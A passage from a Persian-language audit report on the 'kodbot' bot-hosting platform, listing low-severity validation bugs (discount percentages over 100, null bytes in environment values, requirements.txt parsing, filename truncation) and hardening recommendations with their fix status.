- **توضیح مشکل:** str.isdigit() برای ارقامی مثل '²' True است ولی int('²') ValueError می‌دهد (استثنا، state باقی). هیچ سقفی نیست: درصد تخفیف بیش از ۱۰۰ (کد ۵۰۰٪ همه‌ی اشتراک‌ها را رایگان می‌کند)، ساعت بسیار بزرگ در timedelta(hours=...) OverflowError می‌دهد، امتیاز بزرگ‌تر از int64 در SQLite OverflowError می‌دهد. مقدار 0 هم برای درصد/ساعت پذیرفته می‌شود.
- **شرایط وقوع:** ادمین مقدار غیرمعمول یا اشتباه تایپی وارد کند.
- **تأثیر احتمالی:** ساخت کد تخفیف ناخواسته‌ی رایگان‌کننده، استثنا و لاگ خطا؛ فقط برای ادمین.
- **دلیل قرار گرفتن در سطح عادی:** خطای محدود روی ورودی غیرعادی از کاربر مجاز؛ «عادی».
- **راهکار اصلاح:** یک تابع کمکی parse_positive_int(text, min, max) (پذیرش ارقام فارسی با تبدیل صریح، رد سایر موارد) و اعمال بازه‌های منطقی: درصد 1..100، ساعت 1..8760، امتیاز 1..10^9، min_points >= 0.
- **شواهد:** admin.py L435: if text.isdigit(): ... amount = int(text). L531: if dtype in (...) and text.isdigit(): value = int(text) (بدون سقف). L546-L548: if text.isdigit(): hours = int(text); expires = (datetime.now() + timedelta(hours=hours)).isoformat(). commerce.route_state L71-L72: amount_off = int(sub["price"] * discount_val / 100) و final_price = max(0, ...) -> درصد بیش از 100 یعنی قیمت صفر.
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-45 — در stateهای ورود کد خام، پیام غیرمتنی (عکس/استیکر/فایل) کل HTML/CSS/JS پروژه را با رشته‌ی خالی جایگزین می‌کند

- **دسته:** اعتبارسنجی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G6-19
- **فایل و محل دقیق:**
  - `kodbot/handlers/routes/web.py` — route_state web_raw_html_input/web_raw_css_input/web_raw_js_input (L293-L364)؛ stateها در handlers/web/editor.py L53، L112، L159 تنظیم می‌شوند
- **فایلهای مرتبط دیگر:** `kodbot/handlers/web/editor.py`
- **توضیح مشکل:** text در router از message.get('text','') می‌آید؛ اگر کاربر در این state عکس، استیکر یا فایل بفرستد، text='' است و بدون هیچ بررسی‌ای در هر دو ستون (html و html_code) نوشته می‌شود؛ هیچ نسخه‌ی پشتیبانی (web_project_versions) هم ساخته نمی‌شود.
- **شرایط وقوع:** کاربر پس از زدن «✏️ کد خام» به‌جای متن، رسانه یا فایل ارسال می‌کند.
- **تأثیر احتمالی:** از دست رفتن کامل کد پروژه‌ی کاربر بدون امکان بازگردانی.
- **دلیل قرار گرفتن در سطح عادی:** از دست رفتن داده‌ی خود کاربر در ورودی غیرمعمول؛ عادی.
- **راهکار اصلاح:** در این سه شاخه اگر `not text.strip()` باشد پیام خطا بدهید و state را نگه دارید؛ پیش از جایگزینی، نسخه‌ی فعلی را در web_project_versions ذخیره کنید (جدول موجود و بی‌استفاده است).
- **شواهد:** harness: پروژه با html='<h1>important</h1>'؛ cb('web_edit_project:<id>') → cb('web_edit_html_code') → پیام با photo و بدون text → `SELECT html, html_code` = ('', '').
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-46 — مقدار متغیر محیطی حاوی بایت null پذیرفته می‌شود و اجرای ربات را دائماً شکست می‌دهد

- **دسته:** اعتبارسنجی | **اطمینان:** بالا | **منبع (بخشهای ممیزی):** G2-10
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/env_vars.py` — set_bot_env_vars (L99-L108)، build_bot_env (L157-L160)
- **توضیح مشکل:** فقط طول مقدار بررسی می‌شود. فایل .env با errors='ignore' خوانده می‌شود و '\x00' را نگه می‌دارد؛ مقدار ذخیره و در build_bot_env به env پروسه داده می‌شود و subprocess.Popen با ValueError('embedded null byte') شکست می‌خورد.
- **شرایط وقوع:** ورود فایل .env (یا متن) که مقدارش NUL داشته باشد.
- **تأثیر احتمالی:** ربات تا حذف آن متغیر اجرا نمی‌شود؛ watchdog/redeploy/update هر بار با خطای مبهم شکست می‌خورند (update به rollback می‌رود).
- **دلیل قرار گرفتن در سطح عادی:** فقط ربات خود کاربر و با ورودی غیرمعمول → عادی.
- **راهکار اصلاح:** در set_bot_env_vars مقدار دارای '\x00' (و در صورت تمایل سایر کاراکترهای کنترلی به‌جز \t و \n) با پیام روشن رد شود؛ در build_bot_env هم برای داده‌های قدیمی چنین ردیف‌هایی رد و لاگ (بدون مقدار) شوند.
- **شواهد:** اجرای پویا: parse_env_text('C=ab\x00cd') → {'C': 'ab\x00cd'} بدون خطا؛ set_bot_env_vars فقط L103 `len(value.encode("utf-8")) > MAX_ENV_VALUE_BYTES` را چک می‌کند؛ process.py L158 `env=build_bot_env(bot_id)`. (رفتار Popen با NUL از پیاده‌سازی CPython: _posixsubprocess → ValueError: embedded null byte؛ در sandbox قابل اجرا نبود.)
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-47 — پارس requirements.txt نسخه‌ها و extras را دور می‌ریزد و `~=` و کامنت انتهای خط را خراب می‌کند

- **دسته:** اعتبارسنجی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G2-05
- **فایل و محل دقیق:**
  - `kodbot/services/hosting/requirements.py` — collect_bot_requirements (L66-L77)
- **توضیح مشکل:** split روی [>=<!;\[] نسخه‌ی pin‌شده (==، >=، ~=) و extras را حذف می‌کند، پس همیشه آخرین نسخه نصب می‌شود؛ برای `foo~=1.0` خروجی `foo~` است که نام نامعتبر است و نصب شکست می‌خورد؛ کامنت انتهای خط فقط به‌صورت تصادفی (وقتی = دارد) حذف می‌شود و `foo # x` به pip می‌رود؛ خطوط تکراری یکتا نمی‌شوند.
- **شرایط وقوع:** requirements.txt استاندارد با pin نسخه، `~=`، extras یا کامنت انتهای خط.
- **تأثیر احتمالی:** نصب نسخه‌ی ناسازگار با کد کاربر، شکست نصب برای خطوط معتبر و ارسال خطای گمراه‌کننده.
- **دلیل قرار گرفتن در سطح عادی:** رفتار نادرست روی ورودی معمول ولی محدود به ربات خود کاربر → عادی.
- **راهکار اصلاح:** همراه با اعتبارسنجی G2-01: کامنت با `\s+#` حذف شود، خط به نام+extras+specifier معتبر تجزیه و همان رشته‌ی معتبر (با نسخه) به pip داده شود؛ برای شمارش سهمیه/ثبت library_installs فقط نام نرمال‌شده استفاده شود؛ خروجی یکتا شود.
- **شواهد:** اجرای پویا: requirements شامل `foo~=1.0`، `bar==2.0 # pinned`، `baz[extra]>=1` → خروجی ['foo~', 'bar', 'baz'].
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

### L-48 — sanitize_filename با بریدن به ۱۰۰ کاراکتر پسوند فایل را حذف می‌کند

- **دسته:** اعتبارسنجی | **اطمینان:** تأییدشده | **منبع (بخشهای ممیزی):** G2-15
- **فایل و محل دقیق:**
  - `kodbot/utils/files.py` — sanitize_filename (L30-L36، L36)
- **فایلهای مرتبط دیگر:** `kodbot/handlers/hosting/database.py`, `kodbot/handlers/hosting/upload.py`, `kodbot/services/hosting/databases.py`
- **توضیح مشکل:** `base[:100]` از انتها می‌بُرد؛ نام بلند `....db` یا `....py` پسوندش را از دست می‌دهد. در handle_bot_db_file نام پس از sanitize چک می‌شود و فایل .db معتبر با پیام «فقط .db پذیرفته می‌شود» رد می‌شود؛ در extract_db_files_from_zip چک پیش از sanitize است و نام بی‌پسوند بعداً در db_apply_files_service با «نام فایل دیتابیس نامعتبر» رد می‌شود؛ در upload.py فایل .py بلند دیگر نقطه‌ی ورود تشخیص داده نمی‌شود.
- **شرایط وقوع:** ارسال فایل با نام بیش از ۱۰۰ کاراکتر.
- **تأثیر احتمالی:** رد شدن فایل معتبر با پیام گمراه‌کننده.
- **دلیل قرار گرفتن در سطح عادی:** ورودی غیرمعمول، اثر محدود → عادی.
- **راهکار اصلاح:** هنگام بریدن، پسوند (Path(base).suffix تا طول معقول) حفظ و فقط stem کوتاه شود.
- **شواهد:** اجرای پویا: sanitize_filename('a'*120+'.db')[-5:] → 'aaaaa' (پسوند .db حذف شد).
- **وضعیت اصلاح:** ✅ رفعشده (جزئیات: FINAL_REFACTORING_AND_AUDIT_REPORT.md)

## ۵. پیشنهادهای تقویتی (Hardening & Improvements)

> این موارد باگ نیستند و در آمار باگها شمرده نمیشوند. فقط مواردی که ارزش فنی واقعی دارند و پیچیدگی/وابستگی بیدلیل اضافه نمیکنند در مرحلهی اصلاح اجرا میشوند؛ تصمیم دربارهی هر مورد در گزارش نهایی ثبت میشود.

| شناسه | عنوان | اولویت |
|---|---|---|
| H-01 | پردازش ترتیبی آپدیت‌های هر کاربر در dispatch | توصیهشده |
| H-02 | escape امن متن کاربر در پیام‌های Markdown مدیر/صاحب | توصیهشده |
| H-03 | بستن صریح اتصال‌های SQLite در مسیرها | توصیهشده |
| H-04 | انقضای خودکار state کاربر بر اساس updated_at | توصیهشده |
| H-05 | UNIQUE روی شناسه‌ی تراکنش درگاه و ثبت لاگ تطبیق پرداخت | توصیهشده |
| H-06 | executor محدود برای کارهای پس‌زمینه به‌جای thread خام | توصیهشده |
| H-07 | سریال‌سازی اجرای pip و نصب با یک قفل سراسری | توصیهشده |
| H-08 | ثبت ممیزی (audit log) برای اقدامات حساس مدیران | توصیهشده |
| H-09 | بهبود ایزوله‌سازی و پوشش تست‌ها | توصیهشده |
| H-10 | شمارش ارجاعی برای حالت نگهداری و استفاده‌ی یکسان از bot_operation | توصیهشده |
| H-11 | ایمن‌سازی preexec_fn در پروسه‌ی چندنخی | توصیهشده |
| H-12 | مقاوم‌سازی بکاپ/بازگردانی در برابر symlink و مسیرهای manifest | توصیهشده |
| H-13 | ساخت env ربات با allowlist به‌جای denylist واژه‌ها | توصیهشده |
| H-14 | باز کردن دفاعی دیتابیس‌های غیرقابل‌اعتماد کاربر در پروسه‌ی میزبان | توصیهشده |
| H-15 | helper مشترک و اتمیک برای claim درخواست‌های pending_requests | توصیهشده |
| H-16 | دروازه‌ی deny-by-default برای کل دامنه‌ی admin در جدول مسیر | توصیهشده |
| H-17 | تابع مشترک parse امن callback_data در routes/base.py | توصیهشده |
| H-18 | سلسله‌مراتب مدیران: فقط مدیران پایه (env) بتوانند مدیر اضافه یا حذف کنند، با تأیید برای «افزودن به عنوان مدیر» | توصیهشده |
| H-19 | کمتر نشان دادن توکن پرداخت و حذف پیام توکن از چت | توصیهشده |
| H-20 | بررسی کانال پیش از افزودن به کانال‌های اجباری | توصیهشده |
| H-21 | مسدودسازی کاربر (به‌ویژه «کد مخرب») ربات‌های در حال اجرای او را هم متوقف کند | توصیهشده |
| H-22 | فیلتر redaction توکن در logger و helper مشترک برای URLهای حاوی توکن | توصیهشده |
| H-23 | کش کوتاه‌مدت عضویت کانال و حذف UPDATE در هر بررسی | توصیهشده |
| H-24 | زمان‌بند هفتگی مقاوم و یک‌بار-اجرا | توصیهشده |
| H-25 | ارسال همگانی در پس‌زمینه با گزارش پیشرفت | توصیهشده |
| H-26 | محدودیت نرخ برای عملیاتی که به همه‌ی ادمین‌ها پیام می‌دهند | اختیاری |
| H-27 | escape کامل HTML لاگ | اختیاری |
| H-28 | عدم نمایش متن خام استثنا به کاربر | اختیاری |
| H-29 | فهرست مجاز ستون‌ها در _set_bot_fields | اختیاری |
| H-30 | کاهش زمان نگه‌داشتن قفل ربات در watchdog هنگام قطعی بله | اختیاری |
| H-31 | رد hard link و فایل‌های خارج از پوشه در عملیات دیتابیس | اختیاری |
| H-32 | چک حجم کل پیش از snapshot در db_export_service | اختیاری |
| H-33 | تراکنش اتمیک و UPSERT در set_bot_env_vars | اختیاری |
| H-34 | مهلت کلی برای دانلود فایل از بله | اختیاری |
| H-35 | حذف thread مستقل threading.Timer برای هر نمایش مقدار متغیر | اختیاری |
| H-36 | استفاده از secrets برای کلید کتابخانه‌ی اختصاصی | اختیاری |
| H-37 | سقف طول/تعداد برای ورودی‌های آزاد ذخیره‌شونده | اختیاری |
| H-38 | پاک‌سازی داده‌ی کاربر در لاگ «Unhandled callback» | اختیاری |
| H-39 | داشبورد آمار با سه کوئری GROUP BY به‌جای ۴۲ کوئری | اختیاری |
| H-40 | مرحله‌ی تأیید و پیام شفاف برای حذف کتابخانه | اختیاری |
| H-41 | تأیید/رد atomic درخواست scrape و بازبینی | اختیاری |
| H-42 | ارسال دانلودهای پروژه‌ی وب از حافظه به‌جای فایل موقت در LOGS_DIR | اختیاری |
| H-43 | پاک‌سازی نام فایل‌های داخل ZIP خروجی scraper | اختیاری |
| H-44 | نسخه‌گیری پیش از جایگزینی کامل کد پروژه | اختیاری |
| H-45 | پرهیز از f-string در نام ستون و تجمیع نگاشت آیتم‌ها | اختیاری |
| H-46 | کش فهرست مدیران | اختیاری |
| H-47 | پیکربندی یک‌باره‌ی SQLite و ایندکس‌های پرکاربرد | اختیاری |
| H-48 | مدیریت rate limit (429) در api | اختیاری |
| H-49 | پاک‌سازی دوره‌ای MEDIA_DIR | اختیاری |
| H-50 | شکست صریح مهاجرت‌های init_db | اختیاری |
| H-51 | ارسال مستقیم بایت‌های تصویر بدون فایل موقت و محدودیت حجم پاسخ | اختیاری |
| H-52 | قفل‌کردن نسخه‌ی وابستگی‌ها | اختیاری |
| H-53 | عدم فراخوانی شبکه داخل قفل سراسری دعوت | اختیاری |
| H-54 | استفاده از منبع تصادفی امن برای قرعه‌کشی و کدها | اختیاری |

### H-01 — پردازش ترتیبی آپدیت‌های هر کاربر در dispatch

- **اولویت:** توصیهشده | **منبع:** G3-H01, G4_routes-H09, G7-H01
- **فایل یا ماژول مرتبط:** `kodbot/app.py`, `kodbot/handlers/hosting/upload.py`
- **وضعیت فعلی:** همه‌ی آپدیت‌ها بدون ترتیب per-user در ThreadPoolExecutor(16) اجرا می‌شوند و FSM با read-modify-write کامل در DB ذخیره می‌شود.
- **ضعف یا فرصت بهبود:** هر جریان چندمرحله‌ای (آپلود، env، DB، دوبار کلیک روی submit) در معرض شرط مسابقه است؛ G3-06 یک نمونه‌ی ملموس است.
- **راهکار پیشنهادی:** در app.process_update یک قفل یا صف سبک per-user (بر اساس from.id) نگه دارید تا آپدیت‌های یک کاربر ترتیبی ولی کاربران مختلف موازی پردازش شوند؛ عملیات طولانی همچنان با _run_async بیرون از قفل اجرا شوند.
  - _پیشنهاد مکمل (G4_routes-H09):_ قفل سبک per-user (dict از Lock با پاک‌سازی دوره‌ای) در process_update.
  - _پیشنهاد مکمل (G7-H01):_ یک صف/قفل per-user (dict از Lock با پاک‌سازی) یا مسیردهی آپدیت‌های هر user_id به یک worker ثابت؛ سقف آپدیت در صف برای هر کاربر و rate limit ساده (مثلاً N آپدیت در ثانیه).
- **مزیت مورد انتظار:** حذف یک‌جای کل خانواده‌ی شرط‌های مسابقه‌ی FSM بدون تغییر هر handler.
- **وضعیت اجرا:** ✅ رفعشده

### H-02 — escape امن متن کاربر در پیام‌های Markdown مدیر/صاحب

- **اولویت:** توصیهشده | **منبع:** G3-H05, G5-H05, G6-H01, G8-H02
- **فایل یا ماژول مرتبط:** `kodbot/bale/client.py`, `kodbot/handlers/admin/bot_store.py`, `kodbot/handlers/admin/bots.py`, `kodbot/handlers/admin/finance.py`, `kodbot/handlers/admin/libraries.py`, `kodbot/handlers/admin/requests.py`, `kodbot/handlers/admin/tickets.py`, `kodbot/handlers/admin/users.py`, `kodbot/handlers/community/bot_store.py`, `kodbot/handlers/community/profile.py`, `kodbot/handlers/hosting/common.py`, `kodbot/handlers/hosting/deploy.py`, `kodbot/handlers/hosting/update.py`, `kodbot/handlers/libraries.py`, `kodbot/handlers/routes/community.py`, `kodbot/handlers/web/editor.py`, `kodbot/handlers/web/projects.py`, `kodbot/handlers/web/tools.py`, `kodbot/services/libraries.py`, `kodbot/services/lottery.py`, `kodbot/services/reports.py`
- **وضعیت فعلی:** full_name کاربر و bot_name مستقیم در متن Markdown قرار می‌گیرد؛ برخی ارسال‌ها (_notify_owner_of_admin_action، send_message تأیید) fallback متن ساده ندارند.
- **ضعف یا فرصت بهبود:** کاراکترهای Markdown در نام می‌توانند قالب را بشکنند یا ارسال را ناموفق کنند.
- **راهکار پیشنهادی:** استفاده‌ی یکنواخت از _send_md_safe یا یک تابع escape_md برای مقادیر کاربر.
  - _پیشنهاد مکمل (G5-H05):_ یک تابع escape مشترک در bale/ (کنار keyboards) بسازید و همه‌ی مقادیر کاربر در این پیام‌ها را با آن escape کنید. نیازی به تغییر parse_mode نیست.
  - _پیشنهاد مکمل (G6-H01):_ یک تابع md_escape(text) در bale/ (یا ui/) و استفاده‌ی آن فقط روی بخش‌های متغیرِ کاربر؛ برای پیش‌نمایش کد، ارسال با parse_mode=None یا داخل بلوک کد با جایگزینی backtick.
  - _پیشنهاد مکمل (G8-H02):_ استفاده از helper موجود utils.files._md_code یا یک escape مشترک برای مقادیر کاربر؛ ارسال خروجی pip بدون parse_mode.
- **مزیت مورد انتظار:** تحویل مطمئن اعلان‌ها و مقاومت در برابر ورودی خاص.
- **وضعیت اجرا:** ✅ رفعشده

### H-03 — بستن صریح اتصال‌های SQLite در مسیرها

- **اولویت:** توصیهشده | **منبع:** G4_routes-H07, G5-H06
- **فایل یا ماژول مرتبط:** `kodbot/db/connection.py`, `kodbot/handlers/routes/admin.py`, `kodbot/handlers/routes/community.py`, `kodbot/handlers/routes/libraries.py`, `kodbot/handlers/routes/web.py`, `kodbot/handlers/start.py`
- **وضعیت فعلی:** حدود ۳۰ نقطه با الگوی with get_db() as conn استفاده می‌کنند؛ context manager اتصال sqlite3 فقط commit/rollback می‌کند و اتصال را نمی‌بندد (بستن به GC وابسته است).
- **ضعف یا فرصت بهبود:** نگه‌داشتن fd و قفل WAL تا جمع‌آوری زباله، به‌ویژه زیر بار ۱۶ نخ.
- **راهکار پیشنهادی:** اصلاح در لایه‌ی DB (مثلاً get_db به‌صورت context manager که در پایان close می‌کند) تا مسیرها بدون تغییر از آن بهره ببرند؛ مالکیت با بخش DB.
  - _پیشنهاد مکمل (G5-H06):_ get_db را به یک contextmanager تبدیل کنید که commit/rollback کند و در finally اتصال را ببندد. امضای استفاده‌ی `with get_db() as conn` در این بخش تغییری نمی‌خواهد.
- **مزیت مورد انتظار:** مدیریت قطعی منابع و کاهش خطای database is locked.
- **وضعیت اجرا:** ✅ رفعشده

### H-04 — انقضای خودکار state کاربر بر اساس updated_at

- **اولویت:** توصیهشده | **منبع:** G4_routes-H03, G7-H03
- **فایل یا ماژول مرتبط:** `kodbot/db/user_state.py`
- **وضعیت فعلی:** state تا ابد باقی می‌ماند (ستون updated_at ذخیره می‌شود ولی استفاده نمی‌شود).
- **ضعف یا فرصت بهبود:** stateهای فراموش‌شده روزها بعد ورودی کاربر را می‌بلعند (تشدیدکننده‌ی یافته‌ی ۰۶).
- **راهکار پیشنهادی:** get_state stateهای قدیمی‌تر از یک بازه (مثلاً ۲ ساعت) را نادیده گرفته و پاک کند؛ برای stateهای میزبانی، staging هم با cleanup_old_staging هماهنگ است.
  - _پیشنهاد مکمل (G7-H03):_ get_state وضعیت‌های قدیمی‌تر از یک سقف (مثلاً ۲۴ ساعت، و کوتاه‌تر برای stateهای مدیریتی حساس) را منقضی و حذف کند؛ فهرست flowهای طولانی (awaiting_payment و ...) بررسی شود.
- **مزیت مورد انتظار:** کاهش اثر stateهای رهاشده بدون تغییر جریان‌ها.
- **وضعیت اجرا:** ✅ رفعشده

### H-05 — UNIQUE روی شناسه‌ی تراکنش درگاه و ثبت لاگ تطبیق پرداخت

- **اولویت:** توصیهشده | **منبع:** G6-H02, G7-H06
- **فایل یا ماژول مرتبط:** `kodbot/db/schema.py`, `kodbot/handlers/commerce/subscription.py`, `kodbot/services/payments.py`
- **وضعیت فعلی:** جدول payments هیچ قید یکتایی روی transaction_id/provider_id ندارد و پرداخت‌ها فقط پس از فعال‌سازی موفق ثبت می‌شوند.
- **ضعف یا فرصت بهبود:** آپدیت تکراری یا پردازش مجدد (مثلاً پس از اصلاح G6-06) می‌تواند دوبار فعال‌سازی کند؛ پرداخت‌هایی که در فعال‌سازی شکست می‌خورند هیچ ردی ندارند.
- **راهکار پیشنهادی:** ایندکس UNIQUE جزئی روی payments(transaction_id) WHERE transaction_id<>''، درج ردیف «received» پیش از فعال‌سازی و به‌روزرسانی به «paid» در همان تراکنش؛ لاگ ساختاریافته‌ی هر successful_payment (بدون داده‌ی حساس).
  - _پیشنهاد مکمل (G7-H06):_ CREATE UNIQUE INDEX IF NOT EXISTS ... ON payments(transaction_id) WHERE transaction_id IS NOT NULL AND transaction_id<>'' (پس از بررسی تکراری‌های موجود) و درج پرداخت پیش از فعال‌سازی در همان تراکنش؛ در صورت IntegrityError فعال‌سازی انجام نشود.
- **مزیت مورد انتظار:** idempotency سمت DB و امکان ممیزی/تطبیق مالی.
- **وضعیت اجرا:** 🟡 رفع جزئی

### H-06 — executor محدود برای کارهای پس‌زمینه به‌جای thread خام

- **اولویت:** توصیهشده | **منبع:** G3-H06, G7-H08, G6-H03
- **فایل یا ماژول مرتبط:** `kodbot/core/background.py`, `kodbot/handlers/hosting/deploy.py`, `kodbot/handlers/hosting/update.py`, `kodbot/handlers/web/tools.py`
- **وضعیت فعلی:** _run_async و stream_logs برای هر درخواست یک thread جدید daemon می‌سازند.
- **ضعف یا فرصت بهبود:** در بار زیاد یا سوءاستفاده تعداد thread بی‌حد است.
- **راهکار پیشنهادی:** یک ThreadPoolExecutor محدود (مثلاً ۸) برای کارهای طولانی و رد/صف کردن با پیام «مشغول» در صورت پر بودن.
  - _پیشنهاد مکمل (G7-H08):_ یک ThreadPoolExecutor ماژول‌سطح با max_workers محدود (مثلاً 4) و همان ثبت خطا.
  - _پیشنهاد مکمل (G6-H03):_ اجرای _extract_site_zip در یک ThreadPoolExecutor کوچک اختصاصی (۲ worker) یا پشت threading.BoundedSemaphore با پیام «در صف»؛ یک درخواست فعال برای هر کاربر.
- **مزیت مورد انتظار:** کنترل مصرف منابع و رفتار قابل پیش‌بینی زیر بار.
- **وضعیت اجرا:** 🟡 رفع جزئی

### H-07 — سریال‌سازی اجرای pip و نصب با یک قفل سراسری

- **اولویت:** توصیهشده | **منبع:** G2-H01, G8-H01
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/requirements.py`, `kodbot/services/libraries.py`
- **وضعیت فعلی:** pip از چند ترد (تأیید استقرار، آپدیت، redeploy، نصب دستی) به‌طور همزمان روی یک site-packages اجرا می‌شود.
- **ضعف یا فرصت بهبود:** pipهای همزمان روی یک محیط می‌توانند فایل‌های نیمه‌نوشته/RECORD ناسازگار و نصب خراب بسازند؛ مصرف CPU/شبکه بی‌کنترل.
- **راهکار پیشنهادی:** یک threading.Lock ماژول‌سطح (مثلاً در requirements.py) که هر اجرای pip install/uninstall زیر آن انجام شود و پیاده‌سازی مشترک اجرای pip (env امن، timeout) در همین‌جا متمرکز شود.
  - _پیشنهاد مکمل (G8-H01):_ نصب در یک target/venv مشترک جدا برای ربات‌های کاربران (PIP_TARGET یا --target زیر DATA_DIR و افزودن به PYTHONPATH ربات‌ها)، جلوگیری از نصب نام‌های وابستگی خود کدبات (requests, beautifulsoup4, ...) و ترجیح --only-binary.
- **مزیت مورد انتظار:** نصب پایدار و قابل‌پیش‌بینی، کاهش فشار منابع، یک نقطه‌ی واحد برای سیاست امنیتی pip.
- **وضعیت اجرا:** ✅ رفعشده

### H-08 — ثبت ممیزی (audit log) برای اقدامات حساس مدیران

- **اولویت:** توصیهشده | **منبع:** G5-H07, G3-H02
- **فایل یا ماژول مرتبط:** `kodbot/handlers/admin/finance.py`, `kodbot/handlers/admin/managers.py`, `kodbot/handlers/admin/requests.py`, `kodbot/handlers/admin/users.py`, `kodbot/handlers/hosting/env.py`
- **وضعیت فعلی:** تغییر پلن، هدیه یا کسر امتیاز، مسدودسازی، افزودن یا حذف مدیر و تغییر توکن پرداخت در هیچ جا ثبت نمی‌شود (فقط bot_store و pending_requests مقدار reviewed_by را نگه می‌دارند).
- **ضعف یا فرصت بهبود:** با چند مدیر اضافه، بعد از سوءاستفاده نمی‌توان فهمید چه کسی چه کرده.
- **راهکار پیشنهادی:** یک جدول ساده admin_audit(admin_id, action, target, detail, created_at) با یک تابع log_admin_action در db/ بسازید و در این نقاط صدا بزنید. هیچ رازی (مثل توکن) در detail ثبت نشود.
  - _پیشنهاد مکمل (G3-H02):_ در admin_ctx یک log.info بدون درج مقدار (فقط bot_id و نام کلید) و _notify_owner_of_admin_action با «مشاهده‌ی متغیر KEY» اضافه شود.
- **مزیت مورد انتظار:** قابلیت پیگیری و پاسخ به حادثه.
- **وضعیت اجرا:** 🟡 رفع جزئی

### H-09 — بهبود ایزوله‌سازی و پوشش تست‌ها

- **اولویت:** توصیهشده | **منبع:** G8-H06, G4_routes-H10
- **فایل یا ماژول مرتبط:** `tests/test_architecture.py`, `tests/test_services.py`, `tests/test_smoke.py`
- **وضعیت فعلی:** admin_settings (مثلاً extra_admin_ids=[444]) بین تست‌ها باقی می‌ماند؛ برای پرداخت، تخفیف، weekly_stats و میرور هیچ تستی نیست؛ RouteTableTests اولین ast.If هر route_* را زنجیره فرض می‌کند.
- **ضعف یا فرصت بهبود:** وابستگی به ترتیب تست‌ها؛ نبود تست رگرسیون برای باگ‌های بحرانی؛ افزودن یک guard بالای زنجیره تست معماری را بی‌دلیل می‌شکند.
- **راهکار پیشنهادی:** پاک‌سازی تنظیمات در tearDown، افزودن تست‌های رگرسیون برای G8-01..G8-08 و G8-11، و یافتن زنجیره‌ی if بر اساس بزرگ‌ترین elif chain به‌جای اولین If.
  - _پیشنهاد مکمل (G4_routes-H10):_ تست با BaleRecorder: ارسال همه‌ی callbackهای دامنه‌ی admin با کاربر عادی و اطمینان از عدم تغییر جداول؛ و استخراج ایستای callback_dataهای ساخته‌شده در کد و تطبیق با پیشوندهای مسیر.
- **مزیت مورد انتظار:** جلوگیری از بازگشت باگ‌ها و تست‌های پایدارتر.
- **وضعیت اجرا:** ✅ رفعشده

### H-10 — شمارش ارجاعی برای حالت نگهداری و استفاده‌ی یکسان از bot_operation

- **اولویت:** توصیهشده | **منبع:** G1-H01
- **فایل یا ماژول مرتبط:** `kodbot/handlers/hosting/deploy.py`, `kodbot/services/hosting/locks.py`
- **وضعیت فعلی:** bots_in_maintenance یک set است؛ هر خروج از maintenance() شناسه را حذف می‌کند حتی اگر عملیات هم‌پوشان دیگری هنوز فعال باشد. handle_admin_approve_deploy فقط maintenance() را بدون قفل عملیات می‌گیرد.
- **ضعف یا فرصت بهبود:** هم‌پوشانی دو context نگهداری برای یک ربات (مثلاً تأیید استقرار هم‌زمان با حذف یا عملیات دیتابیس روی ربات pending) ربات را زودتر از موعد در معرض watchdog قرار می‌دهد.
- **راهکار پیشنهادی:** استفاده از collections.Counter با افزایش/کاهش زیر _maintenance_guard و is_bot_in_maintenance = count>0؛ تأیید استقرار هم از bot_operation استفاده کند.
- **مزیت مورد انتظار:** حذف پنجره‌ی رقابتی تولید پروسه‌ی تکراری توسط watchdog.
- **وضعیت اجرا:** ✅ رفعشده

### H-11 — ایمن‌سازی preexec_fn در پروسه‌ی چندنخی

- **اولویت:** توصیهشده | **منبع:** G1-H02
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/process.py`
- **وضعیت فعلی:** preexec_fn پس از fork در پروسه‌ای با ده‌ها thread اجرا می‌شود و در مسیر خطا log.warning (قفل logging) صدا می‌زند؛ os.setsid هم دستی صدا زده می‌شود.
- **ضعف یا فرصت بهبود:** مستندات پایتون preexec_fn را در حضور threadها ناامن می‌داند؛ گرفتن قفل logging در فرزند می‌تواند بن‌بست ایجاد کند و Popen والد (و watchdog یا قفل ربات) را منتظر نگه دارد.
- **راهکار پیشنهادی:** حذف هرگونه لاگ/کد پایتونی غیرضروری از preexec_fn (فقط setrlimit)، استفاده از start_new_session=True به‌جای os.setsid، و گزارش شکست محدودیت‌ها در والد با resource.prlimit(proc.pid) یا بررسی پس از اجرا.
- **مزیت مورد انتظار:** حذف ریسک بن‌بست و ساده‌تر شدن مسیر اجرا.
- **وضعیت اجرا:** ✅ رفعشده

### H-12 — مقاوم‌سازی بکاپ/بازگردانی در برابر symlink و مسیرهای manifest

- **اولویت:** توصیهشده | **منبع:** G1-H03
- **فایل یا ماژول مرتبط:** `kodbot/services/hosting/backups.py`, `kodbot/services/hosting/lifecycle.py`
- **وضعیت فعلی:** create_bot_backup مسیرهای manifest را با bot_dir / e['path'] و p.is_file() (که symlink را دنبال می‌کند) بدون _is_within می‌خواند؛ بازگردانی‌ها بین بررسی _is_within و open فاصله‌ی TOCTOU دارند.
- **ضعف یا فرصت بهبود:** ربات در حال اجرا می‌تواند فایل manifest را با symlink به فایل حساس جایگزین کند تا کدبات محتوای آن را در بکاپ بنویسد و بعداً در پوشه‌ی ربات بازگرداند؛ امروز به‌خاطر نبود ایزوله‌سازی (G1-01) امتیاز اضافه نمی‌دهد ولی پس از اصلاح G1-01 به مسیر ارتقای دسترسی تبدیل می‌شود.
- **راهکار پیشنهادی:** رد کردن symlinkها (p.is_symlink() یا os.open با O_NOFOLLOW) و بررسی _is_within برای هر مسیر manifest هنگام zip کردن و نوشتن.
- **مزیت مورد انتظار:** پیش‌نیاز امن بودن ایزوله‌سازی per-uid.
- **وضعیت اجرا:** ✅ رفعشده

### H-13 — ساخت env ربات با allowlist به‌جای denylist واژه‌ها

- **اولویت:** توصیهشده | **منبع:** G2-H02
- **فایل یا ماژول مرتبط:** `kodbot/config/constants.py`, `kodbot/services/hosting/env_vars.py`
